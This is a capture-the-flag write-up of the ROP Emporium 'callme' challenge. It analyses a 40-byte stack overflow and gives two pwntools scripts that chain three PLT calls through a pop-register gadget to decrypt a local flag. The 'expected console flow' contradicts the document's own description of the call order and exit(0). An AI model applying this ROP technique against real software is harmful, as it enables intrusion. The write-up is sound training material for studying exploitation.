# ROP Emporium — `callme` (x86-64) Writeup



## 1. Challenge Overview

| Item | Detail |
|---|---|
| Challenge name | `callme` (based on the ROP Emporium `callme` challenge, with an added file-based flag-decryption stage) |
| Binary | `callme` — x86-64, dynamically linked, not stripped |
| Library | `libcallme.so` — x86-64, PIE, not stripped |
| Supporting files | `key1.dat`, `key2.dat`, `encrypted_flag.dat` |
| Goal | Overflow a stack buffer, build a ROP chain that calls `callme_one()`, `callme_two()`, `callme_three()` in order with the correct 3 arguments each, and trigger decryption/printing of the flag |


---

## 2. Binary Protections

Checked with `checksec`:

| Protection | `callme` | `libcallme.so` |
|---|---|---|
| Arch | amd64 | amd64 |
| PIE | **No** (fixed addresses) | Yes |
| Stack Canary | **No** | No |
| NX (non-exec stack) | Yes | Yes |
| RELRO | Partial | Partial |

The lack of PIE on the main executable is what makes this challenge tractable —
every address inside `callme` (gadgets, `pwnme`, PLT stubs) is a fixed, known
constant. NX is enabled, so shellcode-on-the-stack is out; this is a
pure return-oriented-programming (ROP) target.

![checksec output](.assets/01.png)


---

## 3. Static Analysis — `callme`

### 3.1 `main()`

`main()` sets `stdout` to unbuffered, prints a banner, calls `pwnme()`, then
prints `"Thank you!"` and returns.

### 3.2 `pwnme()` — the vulnerable function

```asm
0000000000400898 <pwnme>:
  400898: push   rbp
  400899: mov    rbp, rsp
  40089c: sub    rsp, 0x20          ; 32-byte local buffer
  4008a0: lea    rax, [rbp-0x20]
  4008a4: mov    edx, 0x20          ; memset(buf, 0, 0x20)
  4008a9: mov    esi, 0x0
  4008ae: mov    rdi, rax
  4008b1: call   memset@plt
  4008b6: mov    edi, 0x4009f0      ; puts("Hope you read the instructions...")
  4008bb: call   puts@plt
  4008c0: mov    edi, 0x400a13
  4008c5: mov    eax, 0x0
  4008ca: call   printf@plt
  4008cf: lea    rax, [rbp-0x20]
  4008d3: mov    edx, 0x200         ; read(0, buf, 0x200)  <-- overflow
  4008d8: mov    rsi, rax
  4008db: mov    edi, 0x0
  4008e0: call   read@plt
  4008e5: mov    edi, 0x400a16      ; puts("Exiting")
  4008ea: call   puts@plt
  4008ef: nop
  4008f0: leave
  4008f1: ret
```

**The bug:** the local buffer is only `0x20` (32) bytes, but `read()` accepts up
to `0x200` (512) bytes with no bounds check → classic stack-based buffer
overflow.

**Offset to the saved return address:**

```
32 bytes (buffer)  +  8 bytes (saved RBP)  =  40 bytes
```

so `payload = b'A' * 40 + <ROP chain>`.

![pwnme disassembly / decompilation](.assets/02.png)

![Stack layout diagram with "AAAA" input](.assets/03.png)


### 3.3 `usefulGadgets` — the ROP gadget

```asm
000000000040093c <usefulGadgets>:
  40093c: pop rdi
  40093d: pop rsi
  40093e: pop rdx
  40093f: ret
```

This single gadget lets us load the first three integer/pointer arguments of
the System V AMD64 calling convention (`rdi`, `rsi`, `rdx`) directly from the
stack — exactly what's needed to call `callme_one/two/three(a, b, c)` via
`ret2plt`.

![Gadget search output](.assets/04.png)


### 3.4 Relevant addresses

| Symbol | Address |
|---|---|
| `pwnme` | `0x0000000000400898` |
| `usefulGadgets` (`pop rdi; pop rsi; pop rdx; ret`) | `0x000000000040093c` |
| `callme_one@plt` | resolved via `elf.plt['callme_one']` |
| `callme_two@plt` | resolved via `elf.plt['callme_two']` |
| `callme_three@plt` | resolved via `elf.plt['callme_three']` |

Required arguments for **every** call (checked inside `libcallme.so`):

```
arg1 = 0xDEADBEEFDEADBEEF
arg2 = 0xCAFEBABECAFEBABE
arg3 = 0xD00DF00DD00DF00D
```

---

## 4. Static Analysis — `libcallme.so`
analyse callme_* code in ghidra 

### 4.1 `callme_one(a, b, c)`

* Validates arguments.
* `malloc(0x21)` → global pointer `g_buf` (33-byte heap buffer).
* `fopen("encrypted_flag.dat", "r")`, `fgets(g_buf, 0x21, fp)`, `fclose(fp)`.
* Prints `"callme_one() called correctly"`.

Effectively: **loads the first 32 bytes of the encrypted flag into `g_buf`.**

### 4.2 `callme_two(a, b, c)`

* Validates arguments.
* `fopen("key1.dat", "r")`.
* Loop `i = 0..15`: `g_buf[i] = g_buf[i] ^ fgetc(fp)`.
* Prints `"callme_two() called correctly"`.

Effectively: **XOR-decrypts `g_buf[0..15]` with the 16 bytes of `key1.dat`.**

### 4.3 `callme_three(a, b, c)`

* Validates arguments.
* `fopen("key2.dat", "r")`.
* Loop `i = 16..31`: `g_buf[i] = g_buf[i] ^ fgetc(fp)`.
* **Additional XOR pass**, using the *call arguments themselves* as key
  material:
  * `g_buf[4:12]  ^= arg1` (`0xDEADBEEFDEADBEEF`)
  * `g_buf[12:20] ^= arg2` (`0xCAFEBABECAFEBABE`)
  * `g_buf[20:28] ^= arg3` (`0xD00DF00DD00DF00D`)
* `puts(g_buf)` → prints the fully decrypted flag.
* `exit(0)`.

**Encryption scheme summary:**

```
plaintext_flag  --XOR key1.dat (bytes 0-15)-->
                --XOR key2.dat (bytes 16-31)-->
                --XOR {arg1,arg2,arg3} (overlapping 8-byte windows @4,12,20)-->
                = encrypted_flag.dat (first 32 bytes read)
```

So decryption requires: correct call order (`one` → `two` → `three`), correct
arguments on every call, and the two key files present on disk.



## 5. Exploitation Strategy

Build a single ROP chain, sent in one `read()` call, that:

1. Pads to the return address with 40 junk bytes.
2. Pivots through `usefulGadgets` three times (once per call) to set up
   `rdi/rsi/rdx` for each `callme_*` invocation.
3. Calls `callme_one@plt`, then `callme_two@plt`, then `callme_three@plt`.

```
[ 40 bytes padding                                  ]
[ pop rdi; pop rsi; pop rdx; ret                     ]
[ arg1 ][ arg2 ][ arg3 ]
[ callme_one@plt                                     ]
[ pop rdi; pop rsi; pop rdx; ret                     ]
[ arg1 ][ arg2 ][ arg3 ]
[ callme_two@plt                                     ]
[ pop rdi; pop rsi; pop rdx; ret                     ]
[ arg1 ][ arg2 ][ arg3 ]
[ callme_three@plt                                    ]
```


### 5.1 Manual chain (`solve.py`)

```python
from pwn import *

binary = './callme'
elf = context.binary = ELF(binary)

callme_one   = elf.plt['callme_one']
callme_two   = elf.plt['callme_two']
callme_three = elf.plt['callme_three']

useful_gadget = 0x000000000040093c   # pop rdi ; pop rsi ; pop rdx ; ret
arg1 = 0xDEADBEEFDEADBEEF
arg2 = 0xCAFEBABECAFEBABE
arg3 = 0xD00DF00DD00DF00D

payload  = b'A' * 40
payload += p64(useful_gadget) + p64(arg1) + p64(arg2) + p64(arg3) + p64(callme_one)
payload += p64(useful_gadget) + p64(arg1) + p64(arg2) + p64(arg3) + p64(callme_two)
payload += p64(useful_gadget) + p64(arg1) + p64(arg2) + p64(arg3) + p64(callme_three)

p = process()
p.clean()
p.sendline(payload)
p.interactive()
```

### 5.2 Automated chain via `pwntools.ROP` (`autoamted.py`)

```python
from pwn import *

context.binary = elf = ELF('./callme')

rop = ROP(elf)
rop.callme_one(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)
rop.callme_two(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)
rop.callme_three(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)

payload = b'A' * 40 + rop.chain()

p = process()
p.clean()
p.sendline(payload)
p.interactive()
```

`pwntools`' `ROP()` object automatically finds the `pop rdi; pop rsi; pop rdx;
ret` gadget and builds an equivalent chain — useful as a sanity check against
the manual version above.

---

## 6. Running the Exploit

```
$ python3 solve.py
```

Expected console flow:

1. `"Thank you!"` from `main()`.
2. `"callme_one() called correctly"`.
3. `"callme_two() called correctly"`.
4. Flag (or partially-decrypted output if `key1.dat`/`key2.dat` on disk are
   placeholder values rather than the real key material).

![Terminal output of a successful run](.assets/05.png)


## 7. Notes & Observations

* The current `key1.dat` / `key2.dat` in this bundle contain sequential
  placeholder bytes (`01 02 ... 10` / `11 12 ... 20`) — confirm whether these
  are the actual key material or need to be regenerated/derived before the
  flag will decrypt cleanly.
* `encrypted_flag.dat` is 60 bytes on disk, but only the **first 32 bytes**
  are ever loaded into `g_buf` (`malloc(0x21)`, `fgets(..., 0x21, ...)`) — the
  remaining bytes are unused by this binary.
* No leak is required since `callme` is not PIE; if a PIE variant is analyzed
  later, an address leak stage (e.g. via `puts@plt` leaking a GOT entry) would
  need to be added before the final chain.


